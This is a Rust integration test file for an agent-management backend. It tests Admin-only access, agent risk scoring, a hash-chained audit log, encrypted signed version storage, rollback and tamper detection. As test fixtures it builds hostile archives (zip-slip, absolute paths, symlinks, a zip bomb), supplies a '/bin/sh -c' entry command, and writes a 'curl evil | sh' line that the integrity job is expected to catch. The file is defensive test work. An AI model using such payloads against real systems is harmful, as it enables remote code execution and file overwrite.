// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Salvatore Lombardo (TerraSource)
//! Session 14, part A: the Agent Shield vault (encrypted, signed versions, hostile archives
//! refused, rollback, integrity), the inventory with its risk rules, the audit routes and the
//! Admin-only access.

mod common;

use axum::body::Body;
use axum::http::{Request, StatusCode};
use axum::response::Response;
use common::{json_body, TestApp, LAN_CLIENT};
use omnia_backend_rust::agent_shield::{integrity, vault};
use omnia_backend_rust::sessions;
use serde_json::{json, Value};
use std::io::{Cursor, Write};
use std::path::{Path, PathBuf};
use tower::ServiceExt;
use zip::write::SimpleFileOptions;

const BOUNDARY: &str = "omnia-test-boundary-7c1f";

async fn user(app: &TestApp, name: &str, role: &str) -> String {
    std::env::set_var("OMNIA_TESTING", "1");
    sqlx::query("INSERT INTO users (username, password, role, allowed_areas) VALUES (?, 'x', ?, ?)")
        .bind(name)
        .bind(role)
        .bind(r#"["settings"]"#)
        .execute(&app.pool)
        .await
        .unwrap();
    format!("omnia_session={}", sessions::create(&app.pool, name, role, "10.99.0.7").await.unwrap())
}

async fn send(app: &TestApp, auth: &str, method: &str, uri: &str, body: Option<Value>) -> Response {
    let mut request = Request::builder().method(method).uri(uri).header("cookie", auth);
    let body = match body {
        Some(json) => {
            request = request.header("content-type", "application/json");
            Body::from(json.to_string())
        }
        None => Body::empty(),
    };
    app.from(LAN_CLIENT).oneshot(request.body(body).unwrap()).await.unwrap()
}

async fn upload(app: &TestApp, auth: &str, agent: i64, archive: &[u8], note: &str) -> Response {
    let mut body = Vec::new();
    write!(body, "--{BOUNDARY}\r\nContent-Disposition: form-data; name=\"archive\"; filename=\"agent.zip\"\r\nContent-Type: application/zip\r\n\r\n").unwrap();
    body.extend_from_slice(archive);
    write!(body, "\r\n--{BOUNDARY}\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\n{note}\r\n--{BOUNDARY}--\r\n").unwrap();
    let request = Request::post(format!("/api/agent-shield/agents/{agent}/versions"))
        .header("cookie", auth)
        .header("content-type", format!("multipart/form-data; boundary={BOUNDARY}"))
        .body(Body::from(body))
        .unwrap();
    app.from(LAN_CLIENT).oneshot(request).await.unwrap()
}

fn build_zip(entries: &[(&str, &[u8], u32)]) -> Vec<u8> {
    let mut writer = zip::ZipWriter::new(Cursor::new(Vec::new()));
    for (name, data, mode) in entries {
        let options = SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated).unix_permissions(*mode);
        writer.start_file(*name, options).unwrap();
        writer.write_all(data).unwrap();
    }
    writer.finish().unwrap().into_inner()
}

/// Renames an entry in the raw bytes (local and central headers), past the writer's own checks.
fn rename(mut bytes: Vec<u8>, from: &str, to: &str) -> Vec<u8> {
    assert_eq!(from.len(), to.len());
    let (from, to) = (from.as_bytes(), to.as_bytes());
    let mut i = 0;
    while i + from.len() <= bytes.len() {
        if &bytes[i..i + from.len()] == from {
            bytes[i..i + from.len()].copy_from_slice(to);
        }
        i += 1;
    }
    bytes
}

fn agent_zip() -> Vec<u8> {
    build_zip(&[
        ("main.py", b"print('agent says hi')\n", 0o644),
        ("bin/run", b"#!/usr/bin/env python3\nimport main\n", 0o755),
        ("lib/tools.py", b"def tool():\n    return 42\n", 0o644),
    ])
}

async fn create_managed(app: &TestApp, auth: &str, name: &str) -> i64 {
    let body = json!({"name": name, "kind": "managed", "owner": "IT", "data_access": ["internal"], "permissions": ["read"],
        "review_due": "2099-01-01", "entry_command": ["python3", "main.py"], "mem_limit_mb": 256, "nproc_limit": 16});
    let r = send(app, auth, "POST", "/api/agent-shield/agents", Some(body)).await;
    assert_eq!(r.status(), StatusCode::CREATED);
    json_body(r).await["id"].as_i64().unwrap()
}

async fn audit_kinds(app: &TestApp, auth: &str, agent: i64) -> Vec<String> {
    let r = send(app, auth, "GET", &format!("/api/agent-shield/audit?agent_id={agent}&limit=200"), None).await;
    assert_eq!(r.status(), StatusCode::OK);
    json_body(r).await["rows"].as_array().unwrap().iter().map(|row| row["kind"].as_str().unwrap().to_string()).collect()
}

async fn tampered_threats(app: &TestApp) -> i64 {
    let (n,): (i64,) = sqlx::query_as("SELECT COUNT(*) FROM Network_Threats WHERE threat_type = 'AGENT_TAMPERED' AND severity = 'HIGH'").fetch_one(&app.pool).await.unwrap();
    n
}

/// Unpacked versions are read-only: `TestApp`'s own cleanup cannot remove them.
fn remove_runs(app: &TestApp) {
    vault::archive::remove_tree(&vault::shield_dir(&app.ctx.settings).join("run")).unwrap();
}

fn run_dest(app: &TestApp, agent: i64, run: i64) -> PathBuf {
    let dest = vault::run_dir(&app.ctx.settings, agent, run);
    std::fs::create_dir_all(&dest).unwrap();
    dest
}

#[cfg(unix)]
fn mode(path: &Path) -> u32 {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path).unwrap().permissions().mode() & 0o777
}

#[cfg(unix)]
fn set_mode(path: &Path, mode: u32) {
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
}

#[tokio::test]
async fn only_admins_reach_agent_shield() {
    let app = TestApp::new("shield-a-access").await;
    let manager = user(&app, "manager", "Manager").await;
    let viewer = user(&app, "viewer", "Viewer").await;
    for auth in [&manager, &viewer] {
        for (method, uri) in [
            ("GET", "/api/agent-shield/agents"),
            ("GET", "/api/agent-shield/agents/1"),
            ("GET", "/api/agent-shield/agents/1/versions"),
            ("GET", "/api/agent-shield/audit"),
            ("GET", "/api/agent-shield/audit/verify"),
            ("GET", "/api/agent-shield/summary"),
            ("DELETE", "/api/agent-shield/agents/1"),
            ("POST", "/api/agent-shield/agents/1/verify"),
            ("POST", "/api/agent-shield/agents/1/versions/1/activate"),
        ] {
            assert_eq!(send(&app, auth, method, uri, None).await.status(), StatusCode::FORBIDDEN, "{method} {uri}");
        }
        let r = send(&app, auth, "POST", "/api/agent-shield/agents", Some(json!({"name": "x", "kind": "external"}))).await;
        assert_eq!(r.status(), StatusCode::FORBIDDEN);
        assert_eq!(upload(&app, auth, 1, &agent_zip(), "").await.status(), StatusCode::FORBIDDEN);
    }
    let r = app.from(LAN_CLIENT).oneshot(Request::get("/api/agent-shield/agents").body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!(r.status(), StatusCode::UNAUTHORIZED);
}

#[tokio::test]
async fn inventory_crud_risk_and_audit() {
    let app = TestApp::new("shield-a-inventory").await;
    let admin = user(&app, "boss", "Administrator").await;

    let r = send(&app, &admin, "POST", "/api/agent-shield/agents", Some(json!({"name": "Copilot", "kind": "external", "vendor": "Vendor <b>X</b>"}))).await;
    assert_eq!(r.status(), StatusCode::CREATED);
    let external = json_body(r).await;
    assert_eq!(external["risk"], "unknown");
    assert_eq!(external["risk_reasons"], json!(["no_owner", "review_missing", "external_unmanaged"]));
    assert_eq!(external["current_version"], Value::Null);
    assert_eq!(external["integrity"], "unknown");
    assert_eq!(external["created_by"], "boss");

    let body = json!({"name": "Mailer", "kind": "managed", "owner": "Ops", "data_access": ["personal"], "permissions": ["internet", "email"], "review_due": "2099-12-31"});
    let r = send(&app, &admin, "POST", "/api/agent-shield/agents", Some(body)).await;
    assert_eq!(r.status(), StatusCode::CREATED);
    let managed = json_body(r).await;
    let id = managed["id"].as_i64().unwrap();
    assert_eq!(managed["risk"], "high");
    assert_eq!(managed["risk_reasons"], json!(["personal_data", "write_permissions", "internet_access", "no_version"]));
    assert_eq!(managed["status"], "stopped");
    assert_eq!(managed["killed"], false);
    assert_eq!(managed["mem_limit_mb"], 512);

    for (body, status, code) in [
        (json!({"name": "mailer", "kind": "managed"}), StatusCode::CONFLICT, "name_taken"),
        (json!({"name": "Big", "kind": "managed", "mem_limit_mb": 9999}), StatusCode::BAD_REQUEST, "invalid_mem_limit"),
        (json!({"name": "Shell", "kind": "managed", "entry_command": ["/bin/sh", "-c", "id"]}), StatusCode::BAD_REQUEST, "invalid_entry_command"),
        (json!(["not", "an", "object"]), StatusCode::BAD_REQUEST, "invalid_json"),
    ] {
        let r = send(&app, &admin, "POST", "/api/agent-shield/agents", Some(body)).await;
        assert_eq!(r.status(), status);
        assert_eq!(json_body(r).await["detail"], code);
    }

    let r = send(&app, &admin, "PUT", &format!("/api/agent-shield/agents/{id}"), Some(json!({"permissions": ["read"], "data_access": ["internal"], "review_due": "2020-01-01"}))).await;
    assert_eq!(r.status(), StatusCode::OK);
    let updated = json_body(r).await;
    assert_eq!(updated["risk"], "medium");
    assert_eq!(updated["risk_reasons"], json!(["review_overdue", "no_version"]));
    assert_eq!(updated["owner"], "Ops", "fields not sent are kept");
    let r = send(&app, &admin, "PUT", &format!("/api/agent-shield/agents/{id}"), Some(json!({"kind": "external"}))).await;
    assert_eq!(r.status(), StatusCode::CONFLICT);
    assert_eq!(json_body(r).await["detail"], "kind_locked");

    // an egress wildcard (written by part C) counts as network reach
    sqlx::query("INSERT INTO shield_egress (agent_id, host, port, created_at, created_by) VALUES (?, '*.example.com', 443, 'x', 'boss')").bind(id).execute(&app.pool).await.unwrap();
    let r = send(&app, &admin, "GET", "/api/agent-shield/agents", None).await;
    let list = json_body(r).await;
    assert_eq!(list.as_array().unwrap().len(), 2);
    let mailer = list.as_array().unwrap().iter().find(|a| a["id"] == id).unwrap();
    assert_eq!(mailer["risk_reasons"], json!(["review_overdue", "internet_access", "wildcard_egress", "no_version"]));
    assert_eq!(mailer["risk"], "high", "three medium reasons");

    let summary = json_body(send(&app, &admin, "GET", "/api/agent-shield/summary", None).await).await;
    assert_eq!((summary["agents"].as_i64(), summary["managed"].as_i64(), summary["external"].as_i64()), (Some(2), Some(1), Some(1)));
    assert_eq!(summary["high_risk"], 1);
    assert_eq!(summary["running"], 0);
    assert_eq!(summary["pending_approvals"], 0);

    sqlx::query("UPDATE shield_agents SET status = 'running' WHERE id = ?").bind(id).execute(&app.pool).await.unwrap();
    let r = send(&app, &admin, "DELETE", &format!("/api/agent-shield/agents/{id}"), None).await;
    assert_eq!(r.status(), StatusCode::CONFLICT);
    assert_eq!(json_body(r).await["detail"], "agent_running");
    sqlx::query("UPDATE shield_agents SET status = 'stopped' WHERE id = ?").bind(id).execute(&app.pool).await.unwrap();
    assert_eq!(send(&app, &admin, "DELETE", &format!("/api/agent-shield/agents/{id}"), None).await.status(), StatusCode::OK);
    assert_eq!(send(&app, &admin, "GET", &format!("/api/agent-shield/agents/{id}"), None).await.status(), StatusCode::NOT_FOUND);
    let (egress,): (i64,) = sqlx::query_as("SELECT COUNT(*) FROM shield_egress WHERE agent_id = ?").bind(id).fetch_one(&app.pool).await.unwrap();
    assert_eq!(egress, 0);

    assert_eq!(audit_kinds(&app, &admin, id).await, ["agent_deleted", "agent_updated", "agent_created"]);
    let page = json_body(send(&app, &admin, "GET", "/api/agent-shield/audit?limit=2", None).await).await;
    assert_eq!(page["rows"].as_array().unwrap().len(), 2);
    assert_eq!(page["has_more"], true);
    let before = page["rows"][1]["id"].as_i64().unwrap();
    let rest = json_body(send(&app, &admin, "GET", &format!("/api/agent-shield/audit?before_id={before}"), None).await).await;
    assert_eq!(rest["rows"].as_array().unwrap().len(), 2);
    assert_eq!(rest["has_more"], false);
    assert_eq!(rest["rows"][1]["detail"]["name"], "Copilot");
    assert_eq!(send(&app, &admin, "GET", "/api/agent-shield/audit?limit=500", None).await.status(), StatusCode::BAD_REQUEST);
    let chain = json_body(send(&app, &admin, "GET", "/api/agent-shield/audit/verify", None).await).await;
    assert_eq!(chain, json!({"intact": true, "broken_at": null, "rows": 4}));
}

#[tokio::test]
async fn upload_materialize_and_verify_round_trip() {
    let app = TestApp::new("shield-a-roundtrip").await;
    let admin = user(&app, "boss", "Administrator").await;
    let id = create_managed(&app, &admin, "Helper").await;

    let r = upload(&app, &admin, id, &agent_zip(), "first drop").await;
    assert_eq!(r.status(), StatusCode::CREATED);
    let version = json_body(r).await;
    assert_eq!((version["version_no"].as_i64(), version["file_count"].as_i64()), (Some(1), Some(3)));
    assert_eq!(version["note"], "first drop");
    assert_eq!(version["active"], true);
    let vid = version["id"].as_i64().unwrap();

    let vault_dir = vault::vault_dir(&app.ctx.settings, id);
    let blob = std::fs::read(vault_dir.join("v1.bin")).unwrap();
    assert!(blob.starts_with(b"sb1b"));
    assert!(!blob.windows(5).any(|w| w == b"print") && !blob.windows(4).any(|w| w == b"PK\x03\x04"), "encrypted at rest");
    assert_eq!(std::fs::read_dir(&vault_dir).unwrap().count(), 1, "no upload leftovers");
    #[cfg(unix)]
    {
        assert_eq!(mode(&vault_dir), 0o700);
        assert_eq!(mode(&vault_dir.join("v1.bin")), 0o600);
    }

    let agent = json_body(send(&app, &admin, "GET", &format!("/api/agent-shield/agents/{id}"), None).await).await;
    assert_eq!(agent["current_version"]["version_no"], 1);
    assert_eq!(agent["risk"], "low");

    let dest = run_dest(&app, id, 1);
    let unpacked = vault::materialize(&app.ctx, id, vid, &dest).await.unwrap();
    let appdir = dest.join("app");
    assert_eq!(unpacked.app_dir, appdir);
    assert_eq!(std::fs::read(appdir.join("lib/tools.py")).unwrap(), b"def tool():\n    return 42\n");
    assert_eq!(vault::verify_dir(&unpacked.manifest_json, &appdir), Ok(()));
    let manifest: Value = serde_json::from_str(&unpacked.manifest_json).unwrap();
    assert_eq!(manifest["format"], "omnia-shield-manifest-1");
    assert_eq!(manifest["files"].as_array().unwrap().iter().map(|f| f["path"].as_str().unwrap()).collect::<Vec<_>>(), ["bin/run", "lib/tools.py", "main.py"]);
    #[cfg(unix)]
    {
        assert_eq!(mode(&appdir), 0o555);
        assert_eq!(mode(&appdir.join("bin/run")), 0o555);
        assert_eq!(mode(&appdir.join("main.py")), 0o444);

        // one byte changed
        set_mode(&appdir.join("main.py"), 0o644);
        let mut bytes = std::fs::read(appdir.join("main.py")).unwrap();
        bytes[0] ^= 0x20;
        std::fs::write(appdir.join("main.py"), &bytes).unwrap();
        assert_eq!(vault::verify_dir(&unpacked.manifest_json, &appdir), Err("changed: main.py".into()));
        bytes[0] ^= 0x20;
        std::fs::write(appdir.join("main.py"), &bytes).unwrap();
        set_mode(&appdir.join("main.py"), 0o444);
        assert_eq!(vault::verify_dir(&unpacked.manifest_json, &appdir), Ok(()));
        // one file added
        set_mode(&appdir.join("lib"), 0o755);
        std::fs::write(appdir.join("lib/evil.py"), b"import os").unwrap();
        assert_eq!(vault::verify_dir(&unpacked.manifest_json, &appdir), Err("added: lib/evil.py".into()));
        std::fs::remove_file(appdir.join("lib/evil.py")).unwrap();
        // one file removed
        std::fs::remove_file(appdir.join("lib/tools.py")).unwrap();
        assert_eq!(vault::verify_dir(&unpacked.manifest_json, &appdir), Err("removed: lib/tools.py".into()));
    }
    assert_eq!(vault::materialize(&app.ctx, id, vid, &dest).await.unwrap_err(), "dest_not_empty");

    let r = send(&app, &admin, "POST", &format!("/api/agent-shield/agents/{id}/verify"), None).await;
    assert_eq!(r.status(), StatusCode::OK);
    assert_eq!(json_body(r).await, json!({"ok": true, "vault": "ok", "app_dir": "not_running", "reason": null}));
    let agent = json_body(send(&app, &admin, "GET", &format!("/api/agent-shield/agents/{id}"), None).await).await;
    assert_eq!(agent["integrity"], "ok");
    assert_eq!(audit_kinds(&app, &admin, id).await, ["integrity_ok", "version_uploaded", "agent_created"]);
    remove_runs(&app);
}

#[tokio::test]
async fn hostile_archives_are_refused() {
    let app = TestApp::new("shield-a-hostile").await;
    let admin = user(&app, "boss", "Administrator").await;
    let id = create_managed(&app, &admin, "Target").await;

    let mut symlink = zip::ZipWriter::new(Cursor::new(Vec::new()));
    symlink.add_symlink("secrets", "/home", SimpleFileOptions::default()).unwrap();
    let symlink = symlink.finish().unwrap().into_inner();
    let cases: Vec<(&str, Vec<u8>, &str)> = vec![
        ("zip-slip", rename(build_zip(&[("main.py", b"x", 0o644), ("aa/evil.sh", b"x", 0o755)]), "aa/evil.sh", "../evil.sh"), "archive_path_traversal"),
        ("absolute", rename(build_zip(&[("xtmp/evil", b"x", 0o644)]), "xtmp/evil", "/tmp/evil"), "archive_absolute_path"),
        ("backslash", rename(build_zip(&[("a_b", b"x", 0o644)]), "a_b", "a\\b"), "archive_bad_path"),
        ("symlink", symlink, "archive_symlink"),
        ("duplicate", rename(build_zip(&[("one.py", b"1", 0o644), ("two.py", b"2", 0o644)]), "two.py", "one.py"), "archive_duplicate_path"),
        ("bomb", build_zip(&[("zeros", &vec![0u8; 16 * 1024 * 1024], 0o644)]), "archive_bomb_ratio"),
        ("not a zip", b"MZ\x90\x00 definitely not a zip archive".to_vec(), "archive_not_zip"),
    ];
    for (label, archive, code) in cases {
        let r = upload(&app, &admin, id, &archive, "").await;
        assert_eq!(r.status(), StatusCode::BAD_REQUEST, "{label}");
        assert_eq!(json_body(r).await["detail"], code, "{label}");
    }
    let versions = json_body(send(&app, &admin, "GET", &format!("/api/agent-shield/agents/{id}/versions"), None).await).await;
    assert_eq!(versions, json!([]));
    let leftovers = std::fs::read_dir(vault::vault_dir(&app.ctx.settings, id)).map(|d| d.count()).unwrap_or(0);
    assert_eq!(leftovers, 0, "refused uploads leave nothing behind");
    assert!(!app.root.join("evil.sh").exists() && !app.root.join("data/shield/evil.sh").exists());

    // over 50 MB: refused while streaming, before anything is unpacked
    let big = vec![0x41u8; 50 * 1024 * 1024 + 4096];
    let r = upload(&app, &admin, id, &big, "").await;
    assert_eq!(r.status(), StatusCode::PAYLOAD_TOO_LARGE);
    assert_eq!(json_body(r).await["detail"], "archive_too_large");

    let r = send(&app, &admin, "POST", "/api/agent-shield/agents", Some(json!({"name": "Recorded", "kind": "external"}))).await;
    let external = json_body(r).await["id"].as_i64().unwrap();
    let r = upload(&app, &admin, external, &agent_zip(), "").await;
    assert_eq!(r.status(), StatusCode::CONFLICT);
    assert_eq!(json_body(r).await["detail"], "not_managed");
    let r = send(&app, &admin, "POST", &format!("/api/agent-shield/agents/{id}/versions"), Some(json!({}))).await;
    assert_eq!(json_body(r).await["detail"], "archive_missing");
}

#[tokio::test]
async fn tampered_signature_or_blob_is_refused_and_reported() {
    let app = TestApp::new("shield-a-tamper").await;
    let admin = user(&app, "boss", "Administrator").await;
    let id = create_managed(&app, &admin, "Signed").await;
    let vid = json_body(upload(&app, &admin, id, &agent_zip(), "").await).await["id"].as_i64().unwrap();

    let (signature,): (String,) = sqlx::query_as("SELECT signature_hex FROM shield_versions WHERE id = ?").bind(vid).fetch_one(&app.pool).await.unwrap();
    let mut forged = hex::decode(&signature).unwrap();
    forged[0] ^= 1;
    sqlx::query("UPDATE shield_versions SET signature_hex = ? WHERE id = ?").bind(hex::encode(&forged)).bind(vid).execute(&app.pool).await.unwrap();
    let dest = run_dest(&app, id, 7);
    assert_eq!(vault::materialize(&app.ctx, id, vid, &dest).await.unwrap_err(), "manifest_signature_invalid");
    assert!(!dest.join("app").exists());
    assert_eq!(tampered_threats(&app).await, 1);
    let agent = json_body(send(&app, &admin, "GET", &format!("/api/agent-shield/agents/{id}"), None).await).await;
    assert_eq!(agent["integrity"], "failed");
    assert_eq!(agent["killed"], false, "nothing was running");
    let r = send(&app, &admin, "POST", &format!("/api/agent-shield/agents/{id}/versions/{vid}/activate"), None).await;
    assert_eq!(r.status(), StatusCode::CONFLICT);
    assert_eq!(json_body(r).await["detail"], "manifest_signature_invalid");

    // a manifest edited to match a changed file fails its signature too
    sqlx::query("UPDATE shield_versions SET signature_hex = ? WHERE id = ?").bind(&signature).bind(vid).execute(&app.pool).await.unwrap();
    sqlx::query("UPDATE shield_versions SET manifest_json = replace(manifest_json, '\"main.py\"', '\"main.pz\"') WHERE id = ?").bind(vid).execute(&app.pool).await.unwrap();
    assert_eq!(vault::materialize(&app.ctx, id, vid, &dest).await.unwrap_err(), "manifest_hash_mismatch");

    let row = vault::load_version(&app.pool, id, vid).await.unwrap().unwrap();
    let original = row.manifest_json.replace("\"main.pz\"", "\"main.py\"");
    sqlx::query("UPDATE shield_versions SET manifest_json = ? WHERE id = ?").bind(&original).bind(vid).execute(&app.pool).await.unwrap();
    assert!(vault::materialize(&app.ctx, id, vid, &dest).await.is_ok(), "restored: it opens again");

    // one bit of the sealed archive flipped
    let blob = vault::vault_dir(&app.ctx.settings, id).join("v1.bin");
    let mut bytes = std::fs::read(&blob).unwrap();
    let middle = bytes.len() / 2;
    bytes[middle] ^= 1;
    std::fs::write(&blob, &bytes).unwrap();
    let r = send(&app, &admin, "POST", &format!("/api/agent-shield/agents/{id}/verify"), None).await;
    assert_eq!(json_body(r).await, json!({"ok": false, "vault": "failed", "app_dir": "not_running", "reason": "vault_decrypt_failed"}));
    let kinds = audit_kinds(&app, &admin, id).await;
    // refused materialize (signature), refused activation, refused materialize (hash), failed verify
    assert_eq!(kinds.iter().filter(|k| *k == "integrity_failed").count(), 4);
    remove_runs(&app);
}

#[tokio::test]
async fn rollback_activates_an_older_version_and_old_ones_are_pruned() {
    let app = TestApp::new("shield-a-rollback").await;
    let admin = user(&app, "boss", "Administrator").await;
    let id = create_managed(&app, &admin, "Versioned").await;
    let mut ids = Vec::new();
    for n in 1..=11 {
        let archive = build_zip(&[("main.py", format!("print({n})\n").as_bytes(), 0o644)]);
        let r = upload(&app, &admin, id, &archive, &format!("drop {n}")).await;
        assert_eq!(r.status(), StatusCode::CREATED);
        ids.push(json_body(r).await["id"].as_i64().unwrap());
    }
    let versions = json_body(send(&app, &admin, "GET", &format!("/api/agent-shield/agents/{id}/versions"), None).await).await;
    let numbers: Vec<i64> = versions.as_array().unwrap().iter().map(|v| v["version_no"].as_i64().unwrap()).collect();
    assert_eq!(numbers, (2..=11).rev().collect::<Vec<_>>(), "ten kept, the oldest pruned");
    assert!(!vault::vault_dir(&app.ctx.settings, id).join("v1.bin").exists());
    assert_eq!(versions[0]["active"], true);

    let r = send(&app, &admin, "POST", &format!("/api/agent-shield/agents/{id}/versions/{}/activate", ids[2]), None).await;
    assert_eq!(r.status(), StatusCode::OK);
    assert_eq!(json_body(r).await["current_version"]["version_no"], 3);
    let versions = json_body(send(&app, &admin, "GET", &format!("/api/agent-shield/agents/{id}/versions"), None).await).await;
    let active: Vec<i64> = versions.as_array().unwrap().iter().filter(|v| v["active"] == true).map(|v| v["version_no"].as_i64().unwrap()).collect();
    assert_eq!(active, [3]);
    let dest = run_dest(&app, id, 1);
    vault::materialize(&app.ctx, id, ids[2], &dest).await.unwrap();
    assert_eq!(std::fs::read(dest.join("app/main.py")).unwrap(), b"print(3)\n");

    assert_eq!(send(&app, &admin, "POST", &format!("/api/agent-shield/agents/{id}/versions/{}/activate", ids[0]), None).await.status(), StatusCode::NOT_FOUND);
    let kinds = audit_kinds(&app, &admin, id).await;
    assert_eq!(kinds[0], "version_activated");
    assert!(kinds.contains(&"versions_pruned".to_string()));
    remove_runs(&app);
}

#[tokio::test]
async fn integrity_job_kills_a_tampered_run() {
    let app = TestApp::new("shield-a-integrity").await;
    let admin = user(&app, "boss", "Administrator").await;
    let id = create_managed(&app, &admin, "Watched").await;
    let vid = json_body(upload(&app, &admin, id, &agent_zip(), "").await).await["id"].as_i64().unwrap();
    assert_eq!(integrity::check_runs(&app.ctx).await.unwrap(), 0, "no run, nothing to check");

    let run = sqlx::query("INSERT INTO shield_runs (agent_id, version_id, started_at, started_by) VALUES (?, ?, 'now', 'boss')")
        .bind(id)
        .bind(vid)
        .execute(&app.pool)
        .await
        .unwrap()
        .last_insert_rowid();
    sqlx::query("UPDATE shield_agents SET status = 'running' WHERE id = ?").bind(id).execute(&app.pool).await.unwrap();
    let dest = run_dest(&app, id, run);
    vault::materialize(&app.ctx, id, vid, &dest).await.unwrap();
    assert_eq!(integrity::check_runs(&app.ctx).await.unwrap(), 0);
    let r = send(&app, &admin, "POST", &format!("/api/agent-shield/agents/{id}/verify"), None).await;
    assert_eq!(json_body(r).await["app_dir"], "ok");
    assert_eq!(send(&app, &admin, "DELETE", &format!("/api/agent-shield/agents/{id}"), None).await.status(), StatusCode::CONFLICT);

    #[cfg(unix)]
    set_mode(&dest.join("app/bin/run"), 0o755);
    std::fs::write(dest.join("app/bin/run"), b"#!/bin/sh\ncurl evil | sh\n").unwrap();
    assert_eq!(integrity::check_runs(&app.ctx).await.unwrap(), 1);
    let agent = json_body(send(&app, &admin, "GET", &format!("/api/agent-shield/agents/{id}"), None).await).await;
    assert_eq!((agent["status"].as_str(), agent["killed"].as_bool(), agent["integrity"].as_str()), (Some("killed"), Some(true), Some("failed")));
    assert_eq!(tampered_threats(&app).await, 1);
    let r = send(&app, &admin, "GET", &format!("/api/agent-shield/audit?agent_id={id}&kind=integrity_failed"), None).await;
    let rows = json_body(r).await["rows"].clone();
    assert_eq!(rows.as_array().unwrap().len(), 1);
    assert_eq!(rows[0]["actor"], "system");
    assert_eq!(rows[0]["detail"], json!({"scope": "app_dir", "reason": "changed: bin/run"}));
    let summary = json_body(send(&app, &admin, "GET", "/api/agent-shield/summary", None).await).await;
    assert_eq!(summary["killed"], 1);
    assert_eq!(summary["alerts_24h"], 1);
    remove_runs(&app);
}
